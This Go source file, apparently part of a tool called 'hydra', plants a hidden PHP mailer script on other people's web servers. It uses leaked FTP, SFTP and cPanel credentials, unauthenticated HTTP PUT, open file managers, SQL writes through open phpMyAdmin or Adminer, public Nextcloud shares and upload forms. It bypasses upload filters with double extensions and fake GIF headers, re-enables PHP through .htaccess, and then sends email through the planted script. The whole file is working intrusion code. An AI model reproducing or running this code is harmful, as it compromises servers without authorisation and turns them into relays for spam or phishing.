package mailer

import (
	"bytes"
	"context"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"path"
	"strings"
	"time"

	"hydra/internal/cpanel"
	"hydra/internal/ftp"
	"hydra/internal/htaccess"
	"hydra/internal/nuage"
	"hydra/internal/pma"
	"hydra/internal/sftp"
	"hydra/internal/upload"
)

// Schema reste variable pour les tests.
var Schema = "https"

// Preuves porte les identifiants FTP recomposés depuis une exposition.
type Preuves struct {
	Hote        string
	Utilisateur string
	Secret      string
}

// Essai associe un nom de fichier a une charge utile.
type Essai struct {
	Nom     string
	Contenu []byte
}

// chargeGIF prefixe un en-tete GIF pour les serveurs qui verifient le type MIME.
func chargeGIF(motDePasse string) []byte {
	return append([]byte("GIF89a\n"), Charge(motDePasse)...)
}

// essais liste les noms et charges essayes, de la forme la plus directe aux
// contournements de filtre.
func essais(motDePasse string) []Essai {
	base := "wp-" + strings.ToLower(motDePasse[:6])
	noms := []string{base + ".php", base + ".phtml", base + ".php5", base + ".phar", base + ".php.jpg"}
	liste := make([]Essai, 0, len(noms)+2)
	for _, nom := range noms {
		liste = append(liste, Essai{Nom: nom, Contenu: Charge(motDePasse)})
	}
	for _, nom := range []string{base + ".php", base + ".php.jpg"} {
		liste = append(liste, Essai{Nom: nom, Contenu: chargeGIF(motDePasse)})
	}
	return liste
}

// Deployer dépose la charge utile sous un nom discret, la vérifie et renvoie
// le lien protégé.
func Deployer(ctx context.Context, cible string, preuves Preuves) (string, error) {
	if preuves.Hote == "" || preuves.Utilisateur == "" || preuves.Secret == "" {
		return "", fmt.Errorf("identifiants FTP incomplets")
	}
	motDePasse := MotDePasse()
	var derniere error
	for _, essai := range essais(motDePasse) {
		chemin, err := ftp.Deposer(preuves.Hote, preuves.Utilisateur, preuves.Secret, true, essai.Nom, essai.Contenu)
		if err != nil {
			chemin, err = ftp.Deposer(preuves.Hote, preuves.Utilisateur, preuves.Secret, false, essai.Nom, essai.Contenu)
			if err != nil {
				chemin, err = sftp.Deposer(preuves.Hote, preuves.Utilisateur, preuves.Secret, essai.Nom, essai.Contenu)
				if err != nil {
					derniere = err
					continue
				}
			}
		}
		lien := Schema + "://" + cible + chemin + "?pass=" + url.QueryEscape(motDePasse)
		if err := verifier(ctx, lien); err != nil {
			lien = "http://" + cible + chemin + "?pass=" + url.QueryEscape(motDePasse)
			if err := verifier(ctx, lien); err != nil {
				derniere = err
				Supprimer(preuves, chemin)
				continue
			}
		}
		return lien, nil
	}
	return "", fmt.Errorf("depot FTP/SFTP impossible: %w", derniere)
}

// verifier réessaie quelques instants: le fichier n'est pas toujours visible
// immédiatement après la fermeture du transfert.
func verifier(ctx context.Context, lien string) error {
	var derniere error
	for essai := 0; essai < 4; essai++ {
		if essai > 0 {
			select {
			case <-ctx.Done():
				return ctx.Err()
			case <-time.After(400 * time.Millisecond):
			}
		}
		derniere = verifierUneFois(ctx, lien)
		if derniere == nil {
			return nil
		}
	}
	return derniere
}

// verifierUneFois appelle le script sans destinataire: il doit répondre qu'il manque.
func verifierUneFois(ctx context.Context, lien string) error {
	client := &http.Client{Timeout: 10 * time.Second}
	request, err := http.NewRequestWithContext(ctx, http.MethodGet, lien, nil)
	if err != nil {
		return err
	}
	reponse, err := client.Do(request)
	if err != nil {
		return err
	}
	defer reponse.Body.Close()
	corps, _ := io.ReadAll(io.LimitReader(reponse.Body, 64*1024))
	if reponse.StatusCode != http.StatusOK {
		return fmt.Errorf("script en HTTP %d", reponse.StatusCode)
	}
	texte := strings.ToLower(string(corps))
	if !strings.Contains(texte, "missing") && !strings.Contains(texte, "sent") {
		return fmt.Errorf("réponse inattendue du script")
	}
	return nil
}

// Supprimer efface un dépôt précédent, en TLS puis en clair.
func Supprimer(preuves Preuves, chemin string) {
	if chemin == "" || preuves.Hote == "" || preuves.Utilisateur == "" || preuves.Secret == "" {
		return
	}
	if ftp.Supprimer(preuves.Hote, preuves.Utilisateur, preuves.Secret, true, chemin) == nil {
		return
	}
	if ftp.Supprimer(preuves.Hote, preuves.Utilisateur, preuves.Secret, false, chemin) == nil {
		return
	}
	_ = sftp.Supprimer(preuves.Hote, preuves.Utilisateur, preuves.Secret, chemin)
}

// DeployerPUT dépose la charge utile en écrivant directement par PUT, sans
// aucun identifiant.
func DeployerPUT(ctx context.Context, cible, chemin string) (string, error) {
	motDePasse := MotDePasse()
	var derniere error
	for _, essai := range essais(motDePasse) {
		distant := strings.TrimSuffix(chemin, "/") + "/" + essai.Nom
		for _, schema := range []string{"https", "http"} {
			adresse := schema + "://" + cible + distant
			if err := ecrirePUT(ctx, adresse, essai.Contenu); err != nil {
				derniere = err
				continue
			}
			lien := adresse + "?pass=" + url.QueryEscape(motDePasse)
			if err := verifier(ctx, lien); err != nil {
				derniere = err
				supprimerPUT(cible, distant, schema)
				continue
			}
			return lien, nil
		}
	}
	return "", fmt.Errorf("depot PUT impossible: %w", derniere)
}

func ecrirePUT(ctx context.Context, adresse string, contenu []byte) error {
	client := &http.Client{Timeout: 30 * time.Second}
	demande, err := http.NewRequestWithContext(ctx, http.MethodPut, adresse, bytes.NewReader(contenu))
	if err != nil {
		return err
	}
	demande.Header.Set("Content-Type", "application/x-httpd-php")
	reponse, err := client.Do(demande)
	if err != nil {
		return err
	}
	defer reponse.Body.Close()
	_, _ = io.Copy(io.Discard, io.LimitReader(reponse.Body, 4096))
	if reponse.StatusCode < 200 || reponse.StatusCode > 299 {
		return fmt.Errorf("PUT en HTTP %d", reponse.StatusCode)
	}
	return nil
}

func supprimerPUT(cible, chemin, schema string) {
	client := &http.Client{Timeout: 10 * time.Second}
	demande, err := http.NewRequest(http.MethodDelete, schema+"://"+cible+chemin, nil)
	if err != nil {
		return
	}
	reponse, err := client.Do(demande)
	if err != nil {
		return
	}
	reponse.Body.Close()
}

// SupprimerPUT retire un depot ecrit par PUT, en TLS puis en clair.
func SupprimerPUT(cible, chemin string) {
	if chemin == "" {
		return
	}
	for _, schema := range []string{"https", "http"} {
		supprimerPUT(cible, chemin, schema)
	}
}

// DeployerEndpoint depose la charge utile via un gestionnaire de fichiers
// (elFinder, KCFinder, FCKeditor), sans aucun identifiant.
func DeployerEndpoint(ctx context.Context, cible, chemin, typeVecteur string) (string, error) {
	motDePasse := MotDePasse()
	var derniere error
	for _, essai := range essais(motDePasse) {
		for _, schema := range []string{"https", "http"} {
			adresse := schema + "://" + cible + chemin
			depose, err := upload.DeposerEndpoint(ctx, typeVecteur, adresse, essai.Nom, essai.Contenu)
			if err != nil {
				derniere = err
				continue
			}
			if !strings.HasPrefix(depose, "/") {
				depose = "/" + depose
			}
			lien := schema + "://" + cible + depose + "?pass=" + url.QueryEscape(motDePasse)
			if err := verifier(ctx, lien); err != nil {
				derniere = err
				upload.SupprimerEndpoint(cible, chemin, depose, typeVecteur)
				continue
			}
			return lien, nil
		}
	}
	return "", fmt.Errorf("depot %s impossible: %w", typeVecteur, derniere)
}

// lire recupere le corps d'une URL pour juger de l'execution.
func lire(ctx context.Context, lien string) ([]byte, error) {
	demande, err := http.NewRequestWithContext(ctx, http.MethodGet, lien, nil)
	if err != nil {
		return nil, err
	}
	client := &http.Client{Timeout: 10 * time.Second}
	reponse, err := client.Do(demande)
	if err != nil {
		return nil, err
	}
	defer reponse.Body.Close()
	corps, _ := io.ReadAll(io.LimitReader(reponse.Body, 64*1024))
	if reponse.StatusCode >= 400 {
		return corps, fmt.Errorf("lecture en HTTP %d", reponse.StatusCode)
	}
	return corps, nil
}

// activerPHP depose un .htaccess reactivant PHP puis reverifie le lien.
func activerPHP(ctx context.Context, ecrire func(nom string, contenu []byte) error, retirer func(nom string), lien string) bool {
	for _, variante := range htaccess.Variantes {
		if err := ecrire(".htaccess", variante); err != nil {
			continue
		}
		if corps, err := lire(ctx, lien); err == nil && htaccess.Execute(corps) {
			return true
		}
		if err := ecrire(".htaccess", []byte("#\n")); err != nil {
			retirer(".htaccess")
		}
	}
	return false
}

// DeployerPMA depose la charge utile par une requete SQL sur un Adminer ouvert.
func DeployerPMA(ctx context.Context, cible, cheminPage string) (string, error) {
	if cheminPage == "" {
		return "", fmt.Errorf("chemin de page absent")
	}
	motDePasse := MotDePasse()
	var derniere error
	for _, extension := range []string{".php", ".phtml"} {
		nom := pma.Prefixe + strings.ToLower(motDePasse[:6]) + extension
		for _, place := range pma.Dossiers(cible) {
			for _, schema := range []string{"https", "http"} {
				page := schema + "://" + cible + cheminPage
				if err := pma.Ecrire(ctx, page, place.Absolu, nom, Charge(motDePasse)); err != nil {
					derniere = err
					continue
				}
				lien := schema + "://" + cible + place.Url + nom + "?pass=" + url.QueryEscape(motDePasse)
				if err := verifier(ctx, lien); err != nil {
					derniere = err
					continue
				}
				if corps, err := lire(ctx, lien); err == nil && !htaccess.Execute(corps) {
					ecrire := func(n string, c []byte) error { return pma.EcrirePma(ctx, page, place.Absolu, n, c) }
					retirer := func(n string) {
						_ = pma.EcrirePma(ctx, page, place.Absolu, pma.NomNettoyeur, pma.Nettoyeur)
						_ = pma.Supprimer(ctx, schema+"://"+cible+place.Url+pma.NomNettoyeur, n)
					}
					if !activerPHP(ctx, ecrire, retirer, lien) {
						derniere = fmt.Errorf("php inactif dans %s", place.Absolu)
						continue
					}
				}
				return lien, nil
			}
		}
	}
	return "", fmt.Errorf("depot SQL impossible: %w", derniere)
}

// DeployerPMApma depose la charge utile par une requete SQL sur un
// phpMyAdmin ouvert, sans identifiant.
func DeployerPMApma(ctx context.Context, cible, cheminPage string) (string, error) {
	if cheminPage == "" {
		return "", fmt.Errorf("chemin de page absent")
	}
	motDePasse := MotDePasse()
	var derniere error
	for _, extension := range []string{".php", ".phtml"} {
		nom := pma.Prefixe + strings.ToLower(motDePasse[:6]) + extension
		for _, place := range pma.Dossiers(cible) {
			for _, schema := range []string{"https", "http"} {
				page := schema + "://" + cible + cheminPage
				if err := pma.EcrirePma(ctx, page, place.Absolu, nom, Charge(motDePasse)); err != nil {
					derniere = err
					continue
				}
				lien := schema + "://" + cible + place.Url + nom + "?pass=" + url.QueryEscape(motDePasse)
				if err := verifier(ctx, lien); err != nil {
					derniere = err
					continue
				}
				if corps, err := lire(ctx, lien); err == nil && !htaccess.Execute(corps) {
					ecrire := func(n string, c []byte) error { return pma.EcrirePma(ctx, page, place.Absolu, n, c) }
					retirer := func(n string) {
						_ = pma.EcrirePma(ctx, page, place.Absolu, pma.NomNettoyeur, pma.Nettoyeur)
						_ = pma.Supprimer(ctx, schema+"://"+cible+place.Url+pma.NomNettoyeur, n)
					}
					if !activerPHP(ctx, ecrire, retirer, lien) {
						derniere = fmt.Errorf("php inactif dans %s", place.Absolu)
						continue
					}
				}
				return lien, nil
			}
		}
	}
	return "", fmt.Errorf("depot SQL phpMyAdmin impossible: %w", derniere)
}

// SupprimerEndpoint retire un depot fait par un gestionnaire de fichiers.
func SupprimerEndpoint(cible, connecteur, chemin, typeVecteur string) {
	if chemin == "" || connecteur == "" {
		return
	}
	upload.SupprimerEndpoint(cible, connecteur, chemin, typeVecteur)
}

func Envoyer(ctx context.Context, lien, de, vers, sujet, corps string) (string, error) {
	cible, err := url.Parse(lien)
	if err != nil {
		return "", err
	}
	requete := cible.Query()
	requete.Set("from", de)
	requete.Set("to", vers)
	requete.Set("subject", sujet)
	requete.Set("body", corps)
	cible.RawQuery = requete.Encode()
	client := &http.Client{Timeout: 20 * time.Second}
	demande, err := http.NewRequestWithContext(ctx, http.MethodGet, cible.String(), nil)
	if err != nil {
		return "", err
	}
	reponse, err := client.Do(demande)
	if err != nil {
		return "", err
	}
	defer reponse.Body.Close()
	texte, _ := io.ReadAll(io.LimitReader(reponse.Body, 2048))
	releve := strings.TrimSpace(string(texte))
	if reponse.StatusCode != http.StatusOK {
		return releve, fmt.Errorf("script en HTTP %d: %s", reponse.StatusCode, releve)
	}
	if !strings.Contains(strings.ToUpper(releve), "SENT") {
		return releve, fmt.Errorf("envoi refusé: %s", releve)
	}
	return releve, nil
}

// DeployerCPanel dépose la charge utile par l'API cPanel, dans public_html.
func DeployerCPanel(ctx context.Context, cible string, preuves Preuves) (string, error) {
	if preuves.Hote == "" || preuves.Utilisateur == "" || preuves.Secret == "" {
		return "", fmt.Errorf("identifiants cPanel incomplets")
	}
	motDePasse := MotDePasse()
	var derniere error
	for _, essai := range essais(motDePasse) {
		chemin, err := cpanel.Deposer(preuves.Hote, preuves.Utilisateur, preuves.Secret, "/public_html", essai.Nom, essai.Contenu)
		if err != nil {
			derniere = err
			continue
		}
		relatif := strings.TrimPrefix(chemin, "/public_html")
		lien := Schema + "://" + cible + relatif + "?pass=" + url.QueryEscape(motDePasse)
		if err := verifier(ctx, lien); err != nil {
			lien = "http://" + cible + relatif + "?pass=" + url.QueryEscape(motDePasse)
			if err := verifier(ctx, lien); err != nil {
				derniere = err
				SupprimerCPanel(preuves, relatif)
				continue
			}
		}
		return lien, nil
	}
	return "", fmt.Errorf("depot cPanel impossible: %w", derniere)
}

// SupprimerCPanel efface un dépôt précédent par l'API cPanel.
func SupprimerCPanel(preuves Preuves, chemin string) {
	if chemin == "" || preuves.Hote == "" || preuves.Utilisateur == "" || preuves.Secret == "" {
		return
	}
	_ = cpanel.Supprimer(preuves.Hote, preuves.Utilisateur, preuves.Secret, "/public_html"+chemin)
}

// DeployerFormulaire dépose la charge utile par un formulaire d'envoi de fichier
// présent sur la page de la preuve.
func DeployerFormulaire(ctx context.Context, cible, cheminPage string) (string, error) {
	if cheminPage == "" {
		return "", fmt.Errorf("chemin de page absent")
	}
	adresse := Schema + "://" + cible + cheminPage
	client := &http.Client{Timeout: 20 * time.Second}
	demande, err := http.NewRequestWithContext(ctx, http.MethodGet, adresse, nil)
	if err != nil {
		return "", err
	}
	reponse, err := client.Do(demande)
	if err != nil {
		return "", err
	}
	defer reponse.Body.Close()
	page, _ := io.ReadAll(io.LimitReader(reponse.Body, 512*1024))
	base, _ := url.Parse(adresse)
	formulaires := upload.Chercher(page, base)
	if len(formulaires) == 0 {
		return "", fmt.Errorf("aucun formulaire d'envoi de fichier")
	}
	motDePasse := MotDePasse()
	var derniere error
	for _, essai := range essais(motDePasse) {
		depose, err := upload.Deposer(ctx, formulaires[0], essai.Nom, essai.Contenu)
		if err != nil {
			derniere = err
			continue
		}
		lien := depose + "?pass=" + url.QueryEscape(motDePasse)
		if err := verifier(ctx, lien); err != nil {
			derniere = err
			SupprimerFormulaire(lien)
			continue
		}
		return lien, nil
	}
	return "", fmt.Errorf("depot par formulaire impossible: %w", derniere)
}

// SupprimerFormulaire efface un dépôt par le script lui-même.
func SupprimerFormulaire(lien string) {
	if lien == "" {
		return
	}
	client := &http.Client{Timeout: 10 * time.Second}
	adresse := lien
	if strings.Contains(adresse, "?") {
		adresse += "&delete=1"
	} else {
		adresse += "?delete=1"
	}
	reponse, err := client.Get(adresse)
	if err != nil {
		return
	}
	reponse.Body.Close()
}

// SupprimerPMApma retire les fichiers deposes par SQL sur un phpMyAdmin en
// deposant un nettoyeur puis en l'appelant.
func SupprimerPMApma(ctx context.Context, cible, cheminPage, urlDepot string) {
	adresse, err := url.Parse(urlDepot)
	if err != nil {
		return
	}
	coupe := strings.LastIndex(adresse.Path, "/")
	if coupe < 0 {
		return
	}
	dossierUrl := adresse.Path[:coupe+1]
	for _, place := range pma.Dossiers(cible) {
		if place.Url != dossierUrl {
			continue
		}
		page := adresse.Scheme + "://" + cible + cheminPage
		_ = pma.EcrirePma(ctx, page, place.Absolu, pma.NomNettoyeur, pma.Nettoyeur)
		if err := pma.Supprimer(ctx, adresse.Scheme+"://"+cible+place.Url+pma.NomNettoyeur, path.Base(adresse.Path)); err == nil {
			return
		}
	}
}

// SupprimerPMA retire les fichiers deposes par SQL sur un Adminer ouvert.
func SupprimerPMA(ctx context.Context, cible, cheminPage, urlDepot string) {
	adresse, err := url.Parse(urlDepot)
	if err != nil {
		return
	}
	coupe := strings.LastIndex(adresse.Path, "/")
	if coupe < 0 {
		return
	}
	dossierUrl := adresse.Path[:coupe+1]
	for _, place := range pma.Dossiers(cible) {
		if place.Url != dossierUrl {
			continue
		}
		page := adresse.Scheme + "://" + cible + cheminPage
		_ = pma.Ecrire(ctx, page, place.Absolu, pma.NomNettoyeur, pma.Nettoyeur)
		if err := pma.Supprimer(ctx, adresse.Scheme+"://"+cible+place.Url+pma.NomNettoyeur, path.Base(adresse.Path)); err == nil {
			return
		}
	}
}

// DeployerNuage depose la charge utile dans un partage public Nextcloud.
func DeployerNuage(ctx context.Context, cible, cheminPage string) (string, error) {
	jeton := jetonPartage(cheminPage)
	if jeton == "" {
		return "", fmt.Errorf("jeton de partage absent")
	}
	milieu := "/"
	if i := strings.Index(cheminPage, "public.php/dav/files/"); i > 1 {
		milieu = cheminPage[:i]
	}
	motDePasse := MotDePasse()
	var derniere error
	for _, extension := range []string{".php", ".txt"} {
		nom := pma.Prefixe + strings.ToLower(motDePasse[:6]) + extension
		for _, schema := range []string{"https", "http"} {
			racine := schema + "://" + cible + milieu
			if err := nuage.Ecrire(ctx, strings.TrimSuffix(racine, "/"), jeton, nom, Charge(motDePasse)); err != nil {
				derniere = err
				continue
			}
			lien := racine + "public.php/dav/files/" + jeton + "/" + nom + "?pass=" + url.QueryEscape(motDePasse)
			if err := verifier(ctx, lien); err != nil {
				derniere = err
				continue
			}
			if corps, err := lire(ctx, lien); err == nil && !htaccess.Execute(corps) {
				racine := strings.TrimSuffix(racine, "/")
				ecrire := func(n string, c []byte) error { return nuage.Ecrire(ctx, racine, jeton, n, c) }
				retirer := func(n string) { _ = nuage.Supprimer(ctx, racine, jeton, n) }
				if !activerPHP(ctx, ecrire, retirer, lien) {
					derniere = fmt.Errorf("php inactif dans le partage")
					continue
				}
			}
			return lien, nil
		}
	}
	return "", fmt.Errorf("depot Nextcloud impossible: %w", derniere)
}

// SupprimerNuage retire un fichier depose dans un partage public Nextcloud.
func SupprimerNuage(cible, cheminPage, urlDepot string) {
	adresse, err := url.Parse(urlDepot)
	if err != nil {
		return
	}
	jeton := jetonPartage(cheminPage)
	if jeton == "" {
		return
	}
	milieu := "/"
	if i := strings.Index(cheminPage, "public.php/dav/files/"); i > 1 {
		milieu = cheminPage[:i]
	}
	_ = nuage.Supprimer(context.Background(), strings.TrimSuffix(adresse.Scheme+"://"+cible+milieu, "/"), jeton, path.Base(adresse.Path))
}

// jetonPartage extrait le jeton d'un chemin de partage public Nextcloud.
func jetonPartage(chemin string) string {
	const marque = "public.php/dav/files/"
	i := strings.Index(chemin, marque)
	if i < 0 {
		return ""
	}
	return strings.Trim(chemin[i+len(marque):], "/")
}
